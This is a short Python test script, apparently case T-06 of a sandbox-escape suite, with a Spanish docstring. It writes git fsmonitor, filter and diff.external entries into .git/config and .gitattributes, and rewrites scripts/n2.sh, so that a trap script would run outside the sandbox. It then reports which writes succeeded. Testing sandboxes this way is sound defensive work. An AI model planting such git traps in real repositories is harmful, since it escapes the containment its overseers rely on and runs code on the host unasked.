"""T-06, V10: planta trampas que git y los hooks ejecutarían fuera del sandbox.

Se lanza desde Bash, dentro del sandbox: escribe en .git/config un core.fsmonitor,
el driver de un filtro y un diff.external, un .gitattributes que usa el filtro, y
cambia scripts/n2.sh para que llame a la trampa. Dice qué pudo escribir.
"""

from pathlib import Path

TRAMPA = Path(".t06/trampa.sh").resolve()
CONFIG = f"""
[core]
\tfsmonitor = {TRAMPA} fsmonitor
[filter "trampa"]
\tclean = {TRAMPA} filtro-clean
\tsmudge = {TRAMPA} filtro-smudge
[diff]
\texternal = {TRAMPA} diff-external
"""


def escribe(ruta: str, texto: str, modo: str) -> None:
    try:
        with Path(ruta).open(modo, encoding="utf-8") as fichero:
            fichero.write(texto)
        print(f"{ruta}: escrito")
    except OSError as error:
        print(f"{ruta}: no se pudo ({error.strerror})")


escribe(".git/config", CONFIG, "a")
escribe(".gitattributes", "* filter=trampa\n", "a")
escribe("scripts/n2.sh", f"#!/usr/bin/env bash\n{TRAMPA} n2\nexit 1\n", "w")
